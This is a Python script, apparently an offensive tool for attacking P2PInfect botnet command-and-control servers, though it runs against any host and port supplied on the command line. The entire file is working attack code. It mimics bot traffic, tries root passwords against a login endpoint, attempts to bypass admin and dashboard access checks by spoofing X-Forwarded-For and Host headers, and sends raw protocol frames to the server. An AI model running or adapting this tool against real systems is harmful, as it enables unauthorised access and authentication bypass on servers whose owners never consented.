#!/usr/bin/env python3
"""
c2_attacker.py — Professional C2 Offense & Mimicry Engine
Supports dynamic bot profiles extracted from forensic analysis.
"""

import sys
import os
import asyncio
import httpx
import json
import re
import time
import struct
from datetime import datetime
from rich.console import Console
from rich.panel import Panel
from rich.theme import Theme

attacker_theme = Theme({
    "info": "cyan",
    "warning": "yellow",
    "danger": "bold red",
    "success": "bold green",
    "header": "bold magenta",
    "req": "bold blue",
    "res": "bold green",
})

console = Console(theme=attacker_theme)

class C2Attacker:
    def __init__(self, host, port=60127, profile_path=None):
        self.host = host
        self.port = port
        self.base_url = f"http://{host}:{port}"
        self.profile = {
            "headers": {
                "User-Agent": "p2pinfect/1.0 (linux; x86_64)",
                "X-Node-ID": "deadbeefcafebabe"
            },
            "mimic_data": [
                {"version": "1.0.0", "cpu_count": 4, "node_id": "deadbeefcafe", "os": "linux"}
            ]
        }
        if profile_path and os.path.exists(profile_path):
            try:
                with open(profile_path, 'r') as f:
                    self.profile.update(json.load(f))
                    console.print(f"[success][+] Loaded profile: {profile_path}[/success]")
            except: pass

        self.client = httpx.AsyncClient(timeout=10.0, verify=False, headers=self.profile.get("headers", {}))
        self.findings = []

    async def close(self):
        await self.client.aclose()

    def display_exchange(self, method, url, req_body, resp):
        console.print(f"\n[req]>>> {method} {url}[/req]")
        console.print(f"[res]<<< [{resp.status_code}] ({len(resp.content)} bytes)[/res]")
        if len(resp.content) > 12 or b"hello world" not in resp.content:
            try: console.print(Panel(json.dumps(resp.json(), indent=2), border_style="green"))
            except: console.print(Panel(resp.text[:500], border_style="green"))

    async def phase_mimic(self):
        console.print("[header] 🤖 Phase: High-Fidelity Bot Mimicry[/header]")
        for path in ["/", "/register", "/sync", "/cmd", "/api/v1/config"]:
            for conf in self.profile.get("mimic_data", []):
                try:
                    r = await self.client.post(f"{self.base_url}{path}", json=conf)
                    self.display_exchange("POST", path, conf, r)
                except: pass

    async def phase_advanced_audit(self):
        console.print("[header] 🚀 Phase: Advanced C2 Audit & Exploitation[/header]")
        # 1. Credential Stuffing
        for p in ["123456", "root", "admin", "P@55w0rd!"]:
            try:
                r = await self.client.post(f"{self.base_url}/login", json={"user": "root", "pass": p})
                if r.status_code == 200 and b"hello world" not in r.content:
                    console.print(f"[success] 🔥 SUCCESS: root:{p}[/success]")
                    self.findings.append(f"Creds: root:{p}")
            except: pass

        # 2. P2P Sync Simulation
        console.print("[info] [*] Attempting P2P Sync...[/info]")
        try:
            payload = b'{"type":"sync","node_id":"deadbeefcafebabe"}'
            frame = struct.pack(">I", len(payload)) + payload
            reader, writer = await asyncio.wait_for(asyncio.open_connection(self.host, self.port), timeout=5.0)
            writer.write(frame); await writer.drain()
            data = await asyncio.wait_for(reader.read(4096), timeout=5.0)
            if data:
                console.print(f"[success] [+] Sync Resp: {data.hex()[:64]}[/success]")
                self.findings.append(f"Sync Active")
            writer.close(); await writer.wait_closed()
        except: pass

    async def phase_dashboard_exploit(self):
        console.print("[header] 🛠️  Phase: Dashboard Exploitation[/header]")
        for path in ["/admin", "/dashboard", "/api/v1/config"]:
            for h in [{"X-Forwarded-For": "127.0.0.1"}, {"Host": "localhost"}]:
                try:
                    r = await self.client.get(f"{self.base_url}{path}", headers=h)
                    if r.status_code == 200 and b"hello world" not in r.content:
                        console.print(f"[success] 🔥 BYPASS: {path} via {list(h.keys())[0]}[/success]")
                except: pass

    async def run_all(self):
        console.print(Panel.fit(f"⚔️  [bold red]C2 ATTACKER v4.2[/bold red]", border_style="bold red"))
        await self.phase_mimic()
        await self.phase_dashboard_exploit()
        await self.phase_advanced_audit()

async def main():
    if len(sys.argv) < 2: sys.exit(1)
    host = sys.argv[1]
    port = 60127
    profile = None
    if len(sys.argv) > 2:
        if sys.argv[2].isdigit():
            port = int(sys.argv[2])
            profile = sys.argv[3] if len(sys.argv) > 3 else None
        else:
            profile = sys.argv[2]
    attacker = C2Attacker(host, port, profile)
    try: await attacker.run_all()
    finally: await attacker.close()

if __name__ == "__main__":
    asyncio.run(main())
